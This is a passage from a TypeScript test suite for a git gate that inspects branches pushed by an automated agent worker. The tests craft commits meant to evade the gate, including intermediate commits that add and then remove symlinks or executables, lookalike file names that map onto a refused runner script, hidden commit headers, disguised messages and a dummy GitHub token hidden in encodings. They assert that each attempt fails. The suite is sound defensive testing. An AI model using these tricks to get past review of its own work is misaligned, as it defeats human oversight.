      return raw(["mktree", "-z", "--missing"], Buffer.concat(lines));
    };
    /** A tree of the base's README plus `entries`. */
    const treeOf = (entries: Entry[]) => mkTree([{ mode: "100644", id: baseReadme, name: "README.md" }, ...entries]);
    /** A commit on `parent` with `tree` and a message of raw bytes, by the bot, and `branch` pointed at it in the bare repository. */
    const commitOn = (branch: string, parent: string, tree: string, message: Buffer | string, extra: string[] = []) => {
      const id = raw(["-c", `user.name=${BOT.name}`, "-c", `user.email=${BOT.email}`, ...extra, "commit-tree", tree, "-p", parent], message);
      raw(["update-ref", `refs/heads/${branch}`, id], "");
      return id;
    };
    /** A commit object written whole on `base`, as commit-tree won't: `header` lines after committer, then `message`. */
    const commitObject = (branch: string, header: string, message: Buffer | string, tree = plainTree) => {
      const who = `${BOT.name} <${BOT.email}> 1700000000 +0000`;
      const head = `tree ${tree}\nparent ${base}\nauthor ${who}\ncommitter ${who}\n${header}\n`;
      const body = typeof message === "string" ? Buffer.from(message) : message;
      const id = raw(["hash-object", "-t", "commit", "-w", "--stdin"], Buffer.concat([Buffer.from(head), body]));
      raw(["update-ref", `refs/heads/${branch}`, id], "");
    };
    const plainTree = treeOf([{ mode: "100644", id: blobOf("y\n"), name: "y.txt" }]);
    const token = "ghp_Ab3dEf5hIj7lMn9pQr1tUv3xYz5bCd7fGh9j";
    const tokenScan = deps({ scanSecrets: (t) => (t.includes(token) ? ["github token"] : []) });
    const fails = (branch: string, check: string, detailHas: string) => {
      const r = gate(input({ branch }));
      const c = r.checks.find((x) => x.name === check);
      return !r.pass && c !== undefined && !c.pass && c.detail.includes(detailHas);
    };

    await section("the gate reads every commit, byte for byte (SMD-4573)", async () => {
      // One commit adds a symlink, a gitlink, an .exe and a NUL-bearing file; the next takes them all away. The net diff is
      // empty of them, but the push carries both commits.
      const link = blobOf("/etc/hosts");
      const bin = blobOf(Buffer.from([1, 0, 2]));
      const exe = blobOf("MZ text\n");
      const t1 = treeOf([
        { mode: "120000", id: link, name: "link" }, { mode: "160000", id: base, name: "sub" },
        { mode: "100644", id: bin, name: "data.dat" }, { mode: "100644", id: exe, name: "tool.exe" },
      ]);
      const c1 = commitOn("agent/smd-9-between", base, t1, "[core] add things (SMD-9)\n");
      const t2 = treeOf([{ mode: "100644", id: blobOf("kept\n"), name: "kept.txt" }]);
      commitOn("agent/smd-9-between", c1, t2, "[core] take them away (SMD-9)\n");
      const between = gate(input({ branch: "agent/smd-9-between" }));
      await ok(() => fails("agent/smd-9-between", "no symlink or submodule", "link (symlink)") && fails("agent/smd-9-between", "no symlink or submodule", "sub (submodule)"), "a symlink and a submodule one commit adds and the next removes fail, though the net diff has neither");
      await ok(() => fails("agent/smd-9-between", "no binary file in the diff", "data.dat") && fails("agent/smd-9-between", "no refused file type", "tool.exe"), "so do a binary file and a refused type an intermediate commit carries");
      // Every commit's subject names the ticket, as the worker's brief says (SMD-4091 PR 3 review passes 2 to 4: a
      // gate that read one commit's subject alone, the first and the last, all but the newest or the oldest, a [core]
      // subject alone, or the whole message for the id passed the rows before). Three branches of three commits: in
      // each a different one's subject is not [core] and names no ticket, though its body does.
      const trees = [plainTree, treeOf([{ mode: "100644", id: blobOf("more\n"), name: "more.txt" }]), treeOf([{ mode: "100644", id: blobOf("most\n"), name: "most.txt" }])];
      for (const unnamed of [0, 1, 2]) {
        let parent = base;
        for (const n of [0, 1, 2]) parent = commitOn(`agent/smd-9-subject${unnamed}`, parent, trees[n], n === unnamed ? `[docs] number ${n + 1} of three\n\nFor SMD-9.\n` : `[core] number ${n + 1} of three (SMD-9)\n`);
      }
      await ok(() => [0, 1, 2].every((unnamed) => { const r = gate(input({ branch: `agent/smd-9-subject${unnamed}` })); return !r.pass && r.checks.some((x) => x.name.includes("names SMD-9") && !x.pass); }), "every commit's subject must name the ticket: of three commits, whichever one's subject is not [core] and names none fails the branch, though its body names it");
      await ok(() => (between.checks.find((c) => c.name === "no symlink or submodule")?.detail ?? "").includes(`[${c1.slice(0, 8)}]`), "each finding names the commit that carried it");

      // Names a pathspec or a UTF-8 read would miss: a symlink named with pathspec magic, and one with a byte that isn't UTF-8.
      const tm = treeOf([{ mode: "120000", id: link, name: ":(glob)z" }, { mode: "120000", id: link, name: Buffer.from([0x6c, 0xff, 0x6e, 0x6b]) }]);
      commitOn("agent/smd-9-names", base, tm, "[core] odd names (SMD-9)\n");
      await ok(() => fails("agent/smd-9-names", "no symlink or submodule", ":(glob)z (symlink)"), "a symlink named with pathspec magic fails (it was read by a pathspec, which matched nothing)");
      await ok(() => fails("agent/smd-9-names", PATH_CHECK, "isn't UTF-8") && fails("agent/smd-9-names", "no symlink or submodule", "(symlink)"), "a name with a byte that isn't UTF-8 fails, and its symlink is still seen");
      const tc = treeOf([{ mode: "100644", id: blobOf("x\n"), name: "a\nb.txt" }]);
      commitOn("agent/smd-9-ctrl", base, tc, "[core] a newline in a name (SMD-9)\n");
      await ok(() => fails("agent/smd-9-ctrl", PATH_CHECK, "doesn't show"), "a name holding a newline fails");

      // Binary bytes past git's first 8,000: the whole blob is read for a NUL.
      const late = treeOf([{ mode: "100644", id: blobOf(Buffer.concat([Buffer.alloc(8100, 0x61), Buffer.from([0, 1, 2])])), name: "notes.txt" }]);
      commitOn("agent/smd-9-late", base, late, "[core] late NUL (SMD-9)\n");
      await ok(() => fails("agent/smd-9-late", "no binary file in the diff", "notes.txt"), "a NUL past git's first 8,000 bytes fails");

      // A file GitHub reads to render the branch.
      const ta = treeOf([{ mode: "100644", id: blobOf("*.txt linguist-generated\n"), name: ".gitattributes" }]);
      commitOn("agent/smd-9-attrs", base, ta, "[core] attributes (SMD-9)\n");
      await ok(() => fails("agent/smd-9-attrs", "no file GitHub reads to render the branch", ".gitattributes"), "a .gitattributes fails");

      // Messages: an encoding header, and bytes that aren't UTF-8 with none.
      commitOn("agent/smd-9-enc", base, plainTree, "[core] encoded (SMD-9)\n", ["-c", "i18n.commitEncoding=ISO-2022-JP"]);
      await ok(() => fails("agent/smd-9-enc", MESSAGE_CHECK, "names an encoding"), "a commit whose header names an encoding fails");
      // commit-tree turns a message that isn't UTF-8 into UTF-8 (reading it as Latin-1), so the object is written whole,
      // as a session's own hash-object could write it.
      commitObject("agent/smd-9-latin", "", Buffer.concat([Buffer.from("[core] caf"), Buffer.from([0xe9]), Buffer.from(" (SMD-9)\n")]));
      await ok(() => fails("agent/smd-9-latin", MESSAGE_CHECK, "isn't UTF-8"), "a message that isn't UTF-8 fails");
      // A token inside an ISO-2022-JP message. git log re-encodes it into other characters, so a scan of log's text misses
      // it; the scan reads the object's own bytes.
      commitOn("agent/smd-9-encsecret", base, plainTree, Buffer.concat([
        Buffer.from("[core] encoded (SMD-9)\n\nkey "), Buffer.from([0x1b, 0x24, 0x42]), Buffer.from(token),
        Buffer.from([0x1b, 0x28, 0x42]), Buffer.from("\n"),
      ]), ["-c", "i18n.commitEncoding=ISO-2022-JP"]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-encsecret", deps: tokenScan })); return !r.pass && r.checks.some((c) => c.name.startsWith("no secret") && !c.pass && c.detail.includes("message")); }, "a token hidden in an ISO-2022-JP message is found: the scan reads the object, not git log's re-encoding");
      // A diff-tree entry the gate can't parse fails the read; it never passes as nothing.
      const junk = deps({ git: (args) => (args.includes("diff-tree") ? { code: 0, stdout: "not an entry\0x\0", stderr: "" } : git(args, fixture)) });
      await ok(() => { const r = gate(input({ deps: junk })); return !r.pass && r.checks.some((c) => c.name === "each commit's changes read" && !c.pass && c.detail.includes("couldn't parse")); }, "a diff-tree entry the gate can't parse fails the read");
      commitOn("agent/smd-9-utf8", base, plainTree, "[core] café, plainly (SMD-9)\n");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-utf8", ticket: { identifier: "SMD-9", verify: [] } })); return passedButRecord(r); }, "a crafted commit with a UTF-8 message and a plain file passes: the crafting itself fails nothing");
    });

    await section("the gate's names, sizes, headers, deletes and failed reads (SMD-4573)", async () => {
      // Names a filesystem reads as another: APFS folds U+017F to s, so this lands as scripts-agent-runner-run.ts on a Mac.
      const run = blobOf("export {}\n");
      commitOn("agent/smd-9-longs", base, treeOf([{ mode: "100644", id: run, name: Buffer.from("\u017Fcripts-agent-runner-run.ts", "utf8") }]), "[core] a lookalike (SMD-9)\n");
      await ok(() => fails("agent/smd-9-longs", PATH_CHECK, "outside plain ASCII"), "a name outside plain ASCII fails (a lookalike a filesystem folds onto a refused name)");
      commitOn("agent/smd-9-dot", base, treeOf([{ mode: "100644", id: run, name: "run.ts." }]), "[core] a trailing dot (SMD-9)\n");
      await ok(() => fails("agent/smd-9-dot", PATH_CHECK, "ending in a dot"), "a name whose part ends in a dot (Windows drops it) fails");
      commitOn("agent/smd-9-space", base, treeOf([{ mode: "100644", id: run, name: "run.ts " }]), "[core] a trailing space (SMD-9)\n");
      await ok(() => fails("agent/smd-9-space", PATH_CHECK, "ending in a dot or a space"), "a name whose part ends in a space (Windows drops it) fails");
      // Names Windows reads as another, each in a branch of its own: a backslash, a stream, a device name, a short name.
      for (const [i, name] of ["scripts\\agent-runner\\run.ts", "run.ts::$DATA", "nul.txt", "SCRIPT~1"].entries()) {
        commitOn(`agent/smd-9-win${i}`, base, treeOf([{ mode: "100644", id: run, name }]), "[core] a Windows name (SMD-9)\n");
      }
      await ok(() => fails("agent/smd-9-win0", PATH_CHECK, "separator") && fails("agent/smd-9-win1", PATH_CHECK, "separator") && fails("agent/smd-9-win2", PATH_CHECK, "device name") && fails("agent/smd-9-win3", PATH_CHECK, "short name"), "a backslash, a stream, a device name and a short name each fail (Windows reads each as another name)");

      await ok(() => ["COM1", "lpt9.log", "CON .txt", "conin$", "CONOUT$.md", "AUX.tar.gz"].every((n) => pathProblem(n)?.includes("device name") === true) && ["a<b>.md", "a|b", "a?b", "a*b", 'a"b'].every((n) => pathProblem(n)?.includes("separator") === true), "Windows device names (git's own rule: spaces or an extension after one, CONIN$ and CONOUT$) and the characters Windows refuses fail");
      await ok(() => pathProblem("SCRIPT~1/run.ts")?.includes("short name") === true && pathProblem("PROGRA~12.TXT")?.includes("short name") === true && pathProblem("emacs.~1~") === null && pathProblem("console.ts") === null && pathProblem("comms/a.ts") === null, "a short name fails, while a backup file (emacs.~1~) and names that only start like a device (console.ts, comms/) pass");
      // Names that differ only in case: one file on a Mac's or Windows's filesystem.
      commitOn("agent/smd-9-case", base, treeOf([{ mode: "100644", id: run, name: "readme.md" }]), "[core] a case twin (SMD-9)\n");
      await ok(() => fails("agent/smd-9-case", "no two names that differ only in case", "readme.md (and README.md)"), "a name differing from the base's README.md only in case fails, naming both");
      const tw1 = commitOn("agent/smd-9-twins", base, treeOf([{ mode: "100644", id: run, name: "Notes.txt" }]), "[core] one (SMD-9)\n");
      const tw2 = commitOn("agent/smd-9-twins", tw1, treeOf([{ mode: "100644", id: run, name: "notes.txt" }]), "[core] the other (SMD-9)\n");
      commitOn("agent/smd-9-twins", tw2, treeOf([]), "[core] neither (SMD-9)\n");
      await ok(() => fails("agent/smd-9-twins", "no two names that differ only in case", "Notes.txt"), "two names one commit and the next add, differing only in case, fail though neither is in the base or the head");
      let blobReads = 0;
      const countingReads = deps({ git: (args) => { if (args.includes("cat-file") && args.includes("blob")) blobReads++; return git(args, fixture); } });
      commitOn("agent/smd-9-copies", base, treeOf([0, 1, 2, 3, 4, 5].map((i) => ({ mode: "100644", id: run, name: `copy${i}.ts` }))), "[core] one blob six times (SMD-9)\n");
      gate(input({ branch: "agent/smd-9-copies", deps: countingReads }));
      await ok(() => blobReads === 1, `one blob named by six paths is read once, by its id (read ${blobReads} times)`);
      await ok(() => gate(input()).checks.find((c) => c.name === "no two names that differ only in case")?.pass === true, "a branch with no two names differing only in case passes the case check");
      // Twins below the top, and of directories: a base with scripts/check-example.ts, read with ls-tree -r.
      const check = blobOf("export const x = 1;\n");
      const scriptsDir = mkTree([{ mode: "100644", id: check, name: "check-example.ts" }]);
      const scriptsBase = commitOn("main-with-scripts", base, treeOf([{ mode: "040000", id: scriptsDir, name: "scripts" }]), "[core] a scripts dir (SMD-1)\n");
      const twinFails = (branch: string, has: string) => { const c = gate(input({ base: scriptsBase, branch })).checks.find((x) => x.name === "no two names that differ only in case"); return c?.pass === false && c.detail.includes(has); };
      const nestedTwin = mkTree([{ mode: "100644", id: check, name: "check-example.ts" }, { mode: "100644", id: blobOf("ATTACKER\n"), name: "Check-example.ts" }]);
      commitOn("agent/smd-9-nested", scriptsBase, treeOf([{ mode: "040000", id: nestedTwin, name: "scripts" }]), "[core] a nested twin (SMD-9)\n");
      await ok(() => twinFails("agent/smd-9-nested", "scripts/Check-example.ts (and scripts/check-example.ts)"), "a twin of a file below the top fails (the base's names are read whole, with -r)");
      commitOn("agent/smd-9-dirtwin", scriptsBase, treeOf([{ mode: "040000", id: scriptsDir, name: "scripts" }, { mode: "040000", id: mkTree([{ mode: "100644", id: check, name: "new.ts" }]), name: "Scripts" }]), "[core] a directory twin (SMD-9)\n");
      commitOn("agent/smd-9-dirfile", scriptsBase, treeOf([{ mode: "040000", id: scriptsDir, name: "scripts" }, { mode: "040000", id: mkTree([{ mode: "100644", id: check, name: "x.txt" }]), name: "readme.md" }]), "[core] a directory named like a file (SMD-9)\n");
      await ok(() => twinFails("agent/smd-9-dirtwin", "Scripts/new.ts (and scripts)") && twinFails("agent/smd-9-dirfile", "readme.md/x.txt (and README.md)"), "a directory twin of a directory, and a directory named like a file, fail: on a checkout they merge or one is lost");

      const exact = blobOf("y".repeat(1_000_000));
      commitOn("agent/smd-9-exact", base, treeOf([{ mode: "100644", id: exact, name: "exact.txt" }]), "[core] exactly 1 MB (SMD-9)\n");
      await ok(() => gate(input({ branch: "agent/smd-9-exact", sizeCapBytes: 3_000_000 })).checks.find((c) => c.name === FILE_CHECK)?.pass === true, "a file of exactly 1,000,000 bytes is not over 1 MB");

      // Headers and subjects git log and GitHub read differently from the gate.
      commitObject("agent/smd-9-sig", "gpgsig -----BEGIN PGP SIGNATURE-----\n \n -----END PGP SIGNATURE-----\n", "[core] signed (SMD-9)\n");
      await ok(() => fails("agent/smd-9-sig", "no commit is signed", "1 signed"), "a commit carrying a signature header fails as signed (the runner has no verifier, so %G? alone reads it unsigned)");
      commitObject("agent/smd-9-hash", "", "# junk SMD-9\n[core] valid subject (SMD-9)\n");
      await ok(() => fails("agent/smd-9-hash", MESSAGE_CHECK, "starts with #"), "a first line starting with # fails (commitlint skips it as a comment; GitHub shows it)");
      commitObject("agent/smd-9-sig256", "gpgsig-sha256 -----BEGIN SSH SIGNATURE-----\n -----END SSH SIGNATURE-----\n", "[core] signed (SMD-9)\n");
      commitObject("agent/smd-9-mergetag", "mergetag object 0000000000000000000000000000000000000000\n type commit\n", "[core] tagged (SMD-9)\n");
      await ok(() => fails("agent/smd-9-sig256", "no commit is signed", "1 signed") && fails("agent/smd-9-mergetag", "no commit is signed", "1 signed"), "a gpgsig-sha256 or a mergetag header fails as a signature");
      commitObject("agent/smd-9-hidden-hdr", "x-hidden text no one sees\n continued\n", "[core] a hidden header (SMD-9)\n");
      await ok(() => fails("agent/smd-9-hidden-hdr", MESSAGE_CHECK, "beyond tree"), "a header line GitHub doesn't show fails");
      // fsck checks nothing after `committer`: a second parent holding text, a second tree, a continuation line, a second
      // author.
      for (const [name, extra] of [
        ["parent", "parent hidden text GitHub never shows\n"], ["tree", "tree hidden words\n"], ["cont", " a continuation under committer\n"],
        ["dupauthor", `author ${BOT.name} <${BOT.email}> 1700000000 +0000\n`],
      ] as const) commitObject(`agent/smd-9-after-${name}`, extra, "[core] after committer (SMD-9)\n");
      await ok(() => ["parent", "tree", "cont", "dupauthor"].every((n) => fails(`agent/smd-9-after-${n}`, MESSAGE_CHECK, "beyond tree")), "a parent of text, a second tree, a continuation line or a second author after committer fails");
      commitObject("agent/smd-9-cr", "", "[core] a subject (SMD-9)\r# [core] another (SMD-9)\n");
      await ok(() => fails("agent/smd-9-cr", MESSAGE_CHECK, "doesn't show"), "a carriage return in a message fails (it makes the message read as other text)");
      commitObject("agent/smd-9-tabbed", "", "[core] a subject (SMD-9)\n\n\tan indented body line\n");
      await ok(() => gate(input({ branch: "agent/smd-9-tabbed" })).checks.find((c) => c.name === MESSAGE_CHECK)?.pass === true, "a tab and newlines in a message are its own: no failure");
      commitObject("agent/smd-9-hdrsecret", `x-note ${token}\n`, "[core] a note (SMD-9)\n");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-hdrsecret", deps: tokenScan })); return !r.pass && r.checks.some((c) => c.name.startsWith("no secret") && !c.pass); }, "a token in a commit's header is found (the scan reads the whole object)");
      commitOn("agent/smd-9-namesecret", base, treeOf([{ mode: "100644", id: blobOf(""), name: `${token}.txt` }]), "[core] an empty file (SMD-9)\n");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-namesecret", deps: tokenScan })); return !r.pass && r.checks.some((c) => c.name.startsWith("no secret") && !c.pass); }, "a token in an empty file's name is found (its diff has no +++ line, so the diff --git line is scanned)");

      // Deleting a refused, dependency or rendering file is still a change to it; deleting an old .png isn't refused.
      const keep = { mode: "100644", id: blobOf("SELECT 1;\n"), name: "keep.sql" };
      const filesBase = commitOn("main-with-files", base, treeOf([
        keep, { mode: "100644", id: blobOf("{}\n"), name: "package.json" },
        { mode: "100644", id: blobOf("* -diff\n"), name: ".gitattributes" }, { mode: "100644", id: blobOf("png\n"), name: "old.png" },
      ]), "[core] files to delete (SMD-1)\n");
      commitOn("agent/smd-9-deletes", filesBase, treeOf([keep]), "[core] delete them (SMD-9)\n");
      const del = gate(input({ base: filesBase, branch: "agent/smd-9-deletes" }));
      const failed = (name: string) => del.checks.find((c) => c.name === name)?.pass === false;
      await ok(() => failed("no refused path in the diff") && failed("no new dependency") && failed("no file GitHub reads to render the branch"), "deleting package.json or .gitattributes fails, as a change to either does");
      await ok(() => del.checks.find((c) => c.name === "no refused file type")?.pass === true && del.checks.find((c) => c.name === "no binary file in the diff")?.pass === true, "deleting an old file of a refused type passes: nothing of it is pushed");

      // Each git read that fails is a failed check, never a pass.
      const failing = (what: (a: string[]) => boolean) => deps({ git: (args) => (what(args) ? { code: 128, stdout: "", stderr: "fatal: no" } : git(args, fixture)) });
      const readFails = (d: GateDeps, check: string, has = "") => { const r = gate(input({ deps: d })); const c = r.checks.find((x) => x.name === check); return !r.pass && c?.pass === false && c.detail.includes(has); };
      await ok(() => readFails(failing((a) => a.includes("diff-tree")), "each commit's changes read", "fatal"), "a diff-tree that fails is a failed read");
      await ok(() => readFails(failing((a) => a.includes("cat-file") && a.includes("-s")), "each commit's changes read", "size couldn't be read"), "a blob whose size can't be read is a failed read");
      await ok(() => readFails(failing((a) => a.includes("cat-file") && a.includes("blob")), "each commit's changes read", "content couldn't be read"), "a blob whose content can't be read is a failed read");
      await ok(() => readFails(failing((a) => a.includes("cat-file") && a.includes("commit")), MESSAGE_CHECK, "couldn't be read"), "a commit object that can't be read is a failed check");
      await ok(() => readFails(failing((a) => a.includes("show")), "no secret in the commits, messages or report", "couldn't be read"), "a commit's changes the secret scan can't read fail it");
      await ok(() => gate(input({ deps: failing((a) => a.includes("show")) })).checks.find((c) => c.name === HOST_PATH_CHECK)?.pass === true, "and the host-path check, whose detail names only paths found, doesn't call an unread commit a host path (SMD-5199 review pass 1)");
      await ok(() => readFails(failing((a) => a.includes("ls-tree")), "each commit's changes read", "the names in"), "a tree whose names can't be listed (for the case check) is a failed read");
      await ok(() => { const r = checkDiff(input(), [{ hash: base, parents: 2, an: "", ae: "", cn: "", ce: "", sign: "N" }]); return r.checks.find((c) => c.name === "each commit's changes read")?.detail.includes("2 parents") === true; }, "a commit of two parents (which diff-tree prints nothing for) is a failed read, not a clean one");
      await ok(() => checkDiff(input(), []).checks.find((c) => c.name === "each commit's changes read")?.pass === false, "no commits to read is a failed read");
    });

    await section("the per-file cap: the base's own big text files may be edited, within their bound (SMD-4967)", async () => {
      // A base like main: a text file over 1 MB (the suites, the consistency checker), a binary one, and one just under.
      const bigText = "a line of the suite\n".repeat(60_000); // 1,200,000 bytes
      const nearText = "n".repeat(999_990);
      const bigBin = Buffer.concat([Buffer.from([0]), Buffer.alloc(1_199_999, 0x61)]);
      const baseFiles: Record<string, string | Buffer> = { "big.ts": bigText, "near.ts": nearText, "big.dat": bigBin };
      const filesTree = (files: Record<string, string | Buffer | null>, modes: Record<string, string> = {}) => {
        const all: Record<string, string | Buffer | null> = { ...baseFiles, ...files };
        return treeOf(Object.entries(all).filter((e): e is [string, string | Buffer] => e[1] !== null).map(([name, content]) => ({ mode: modes[name] ?? "100644", id: blobOf(content), name })));
      };
      const bigBase = commitOn("main-with-big", base, filesTree({}), "[core] big files (SMD-1)\n");
      // As the runner's git does for size.ts: `maxBytes` stops git past that much output, and `overflow` says so.
      const bounded: GitRun = (args, opts) => {
        const r = Bun.spawnSync([GIT, ...args], { cwd: fixture, env: { PATH: "/usr/bin:/bin", HOME: fixture, GIT_CONFIG_GLOBAL: join(fixture, "gitconfig"), GIT_CONFIG_NOSYSTEM: "1" }, stdout: "pipe", stderr: "pipe", ...(opts?.maxBytes === undefined ? {} : { maxBuffer: opts.maxBytes }) });
        return { code: r.exitCode ?? -1, stdout: r.stdout.toString(), stderr: r.stderr.toString(), overflow: r.exitedDueToMaxBuffer === true, stdoutBytes: r.stdout.length, boundBytes: opts?.maxBytes };
      };
      const capCheck = (r: GateResult) => r.checks.find((c) => c.name === FILE_CHECK);
      const binCheck = (r: GateResult) => r.checks.find((c) => c.name === "no binary file in the diff");
      /** For a label: the gate's failed checks but the change record's, which these branches don't add, or nothing. */
      const said = (r: GateResult) => { const failed = r.checks.filter((c) => !c.pass && c.name !== RECORD_CHECK); return failed.length === 0 ? "" : `: ${failed.map((c) => `${c.name} — ${c.detail}`).join("; ")}`; };
      /** The gated branches on which the gate's cap check and size.ts's bounds (run before it) disagreed. */
      const disagreed: string[] = [];
      let n = 0;
      /** A branch on bigBase of one commit per step, each step's files laid over the base's; the gate's verdict. */
      const gated = (...steps: { files: Record<string, string | Buffer | null>; modes?: Record<string, string> }[]) => {
        const branch = `agent/smd-9-cap-${n++}`;
        let tip = bigBase;
        for (const [i, s] of steps.entries()) tip = commitOn(branch, tip, filesTree(s.files, s.modes), `[core] step ${i} (SMD-9)\n`);
        const r = gate(input({ base: bigBase, branch, sizeCapBytes: 3_000_000 }));
        const bounds = sizeProblem(bounded, bare, bigBase, tip);
        // Agreed: both pass, or the gate's cap check fails and the bounds refuse on the per-file cap itself.
        if (capCheck(r)?.pass === true ? bounds !== null : bounds?.bound !== "file") disagreed.push(`${branch}: gate ${capCheck(r)?.detail || "pass"}, bounds ${bounds?.problem ?? "pass"}`);
        return r;
      };

      const edited = gated({ files: { "big.ts": `${bigText}one more line of the suite\n` } });
      await ok(() => passedButRecord(edited), `an edit to a text file the base holds over 1 MB passes every check but the record's${said(edited)}`);
      const shrunkExec = gated({ files: { "big.ts": bigText.slice(20) }, modes: { "big.ts": "100755" } });
      await ok(() => passedButRecord(shrunkExec), `shrinking one, and making it executable, passes${said(shrunkExec)}`);
      const atCap = gated({ files: { "big.ts": bigText + "g".repeat(GROWTH_CAP) } });
      await ok(() => capCheck(atCap)?.pass === true, `growing one by exactly ${GROWTH_CAP} bytes passes`);
      const pastCap = gated({ files: { "big.ts": bigText + "g".repeat(GROWTH_CAP + 1) } });
      await ok(() => capCheck(pastCap)?.pass === false && capCheck(pastCap)?.detail.includes(`big.ts (${1_200_000 + GROWTH_CAP + 1} bytes, 1200000 on the base: grown more than ${GROWTH_CAP})`) === true, "growing one by a byte more fails, naming its size in the branch and on the base, and the rule");
      // Growth is measured against the base, not each commit's parent: two steps, each within the bound of the last.
      const stepwise = gated({ files: { "big.ts": bigText + "s".repeat(200_000) } }, { files: { "big.ts": bigText + "s".repeat(400_000) } });
      await ok(() => capCheck(stepwise)?.pass === false && capCheck(stepwise)?.detail.includes("1600000 bytes, 1200000 on the base") === true, "two commits each growing it 200 KB fail: 400 KB past the base's size");
      // A commit in the middle grown past the bound, the last back within it: every commit is pushed.
      const middle = gated({ files: { "big.ts": bigText + "m".repeat(GROWTH_CAP + 1) } }, { files: { "big.ts": `${bigText}x\n` } });
      await ok(() => capCheck(middle)?.pass === false && capCheck(middle)?.detail.includes("grown more than") === true, "a commit in the middle grown past the bound fails, though the last is within it");
      const fresh = gated({ files: { "new.ts": bigText } });
      await ok(() => capCheck(fresh)?.pass === false && capCheck(fresh)?.detail.includes("new.ts (1200000 bytes, and no regular file over 1000000 bytes at that path on the base)") === true, "a new text file over 1 MB fails, even a copy of the base's big file");
      const pushed = gated({ files: { "near.ts": `${nearText}${"n".repeat(20)}` } });
      await ok(() => capCheck(pushed)?.pass === false && capCheck(pushed)?.detail.includes("near.ts (1000010 bytes, 999990 on the base: pushed over 1000000)") === true, "a file the base holds under 1 MB, pushed over it, fails");
      const binEdit = gated({ files: { "big.dat": Buffer.concat([bigBin, Buffer.from("more")]) } });
      await ok(() => capCheck(binEdit)?.pass === true && binCheck(binEdit)?.pass === false && binCheck(binEdit)?.detail.includes("big.dat") === true, "an edit to a binary file the base holds over 1 MB fails as binary: the gate reads it whole");
      const binNew = gated({ files: { "new.dat": bigBin } });
      await ok(() => capCheck(binNew)?.pass === false && binCheck(binNew)?.pass === true, "a new binary file over 1 MB fails the cap, unread");
      const lateNul = gated({ files: { "big.ts": `${bigText}\0` } });
      await ok(() => capCheck(lateNul)?.pass === true && binCheck(lateNul)?.pass === false, "a NUL added past the first 1 MB of the base's big text file fails as binary");
      const modeOnly = gated({ files: {}, modes: { "big.ts": "100755" } });
      await ok(() => passedButRecord(modeOnly) && capCheck(modeOnly)?.pass === true && binCheck(modeOnly)?.pass === true, `a mode change alone of the base's big text file passes${said(modeOnly)}`);
      const binMode = gated({ files: {}, modes: { "big.dat": "100755" } });
      await ok(() => capCheck(binMode)?.pass === true && binCheck(binMode)?.pass === false, "a mode change alone of the base's big binary file fails as binary: the gate reads it whole");
      const deleted = gated({ files: { "big.ts": null, "near.ts": null } });
      await ok(() => passedButRecord(deleted), `deleting the base's big files passes${said(deleted)}`);
      // Two paths whose bytes aren't UTF-8 read as one name: the bounds refuse the tree, whichever sorts first (keyed by
      // name, one would hide the other), and the gate fails the path, its blob unread.
      for (const [onBase, added] of [["big\xff.ts", "big\xfe.ts"], ["big\xfe.ts", "big\xff.ts"]]) {
        const entry = (name: string, content: string) => ({ mode: "100644", id: blobOf(content), name: Buffer.from(name, "latin1") });
        const baseEntry = entry(onBase, bigText);
        const twinBase = commitOn(`main-with-${onBase.charCodeAt(3).toString(16)}`, base, treeOf([baseEntry]), "[core] a big file with a byte that isn't UTF-8 (SMD-1)\n");
        const branch = `agent/smd-9-twin-${added.charCodeAt(3).toString(16)}`;
        const twinEntry = entry(added, `${bigText}other\n`);
        const tip = commitOn(branch, twinBase, treeOf([baseEntry, twinEntry]), "[core] add a twin (SMD-9)\n");
        const blobReads: string[][] = [];
        const counting = deps({ git: (args) => { if (args.includes("cat-file") && args.includes(twinEntry.id)) blobReads.push(args); return git(args, fixture); } });
        const twin = gate(input({ base: twinBase, branch, sizeCapBytes: 3_000_000, deps: counting }));
        const bounds = sizeProblem(bounded, bare, twinBase, tip);
        await ok(() => bounds?.bound === "names" && /holds two paths that read as one name/.test(bounds.problem), `the bounds refuse a branch adding a twin that sorts ${added === "big\xfe.ts" ? "first" : "last"} beside the base's big file`);
        await ok(() => twin.checks.find((c) => c.name === PATH_CHECK)?.pass === false && capCheck(twin)?.pass === true && binCheck(twin)?.pass === true && blobReads.length === 0, "and the gate fails its path, reading no blob of it");
        // Across trees: the commit that adds the twin deletes the base's file, so no tree holds both, and the new file's
        // decoded name is the base's. The bounds give it no allowance; the gate fails its path, reading no blob of it.
        const swapBranch = `agent/smd-9-swap-${added.charCodeAt(3).toString(16)}`;
        const swapped = commitOn(swapBranch, twinBase, treeOf([twinEntry]), "[core] swap the big file (SMD-9)\n");
        const swapBounds = sizeProblem(bounded, bare, twinBase, swapped);
        await ok(() => swapBounds?.bound === "file" && swapBounds.problem.includes("at a path holding U+FFFD"), "the base's twin path deleted in the commit that adds the other takes no allowance from it");
        const swapGate = gate(input({ base: twinBase, branch: swapBranch, sizeCapBytes: 3_000_000 }));
        await ok(() => swapGate.checks.find((c) => c.name === PATH_CHECK)?.pass === false && capCheck(swapGate)?.pass === true, "and the gate fails its path");
        // A base that holds twins is the runner's to see to: its tree can't be read as git holds it.
        if (added === "big\xff.ts") {
          const onTwins = commitOn("agent/smd-9-on-twins", tip, treeOf([baseEntry, twinEntry, { mode: "100644", id: blobOf("x\n"), name: "x.txt" }]), "[core] a small change (SMD-9)\n");
          const r = sizeProblem(bounded, bare, tip, onTwins);
          await ok(() => r?.bound === "unread" && /the base's tree \([0-9a-f]+\) holds two paths/.test(r.problem), "a base holding twins is a failed read, not a bound the branch is over");
          await ok(() => gate(input({ base: tip, branch: "agent/smd-9-on-twins" })).checks.find((c) => c.name === "each commit's changes read")?.detail.includes("two paths that read as one name") === true, "and the gate says so");
        }
      }
      await ok(() => disagreed.length === 0, `size.ts's bounds and the gate's cap check agree on every branch above${disagreed.length ? `: ${disagreed.join(" | ")}` : ""}`);
      // The base's listing read with sizes, and one that doesn't parse is a failed read, not a base with no big file
      // (on agent/smd-9-cap-0, `edited`'s branch, the section's first).
      const garbled = deps({ git: (args) => (args.includes("ls-tree") && args.includes("-l") ? { code: 0, stdout: "not a listing\0", stderr: "" } : git(args, fixture)) });
      const unparsed = gate(input({ base: bigBase, branch: "agent/smd-9-cap-0", sizeCapBytes: 3_000_000, deps: garbled }));
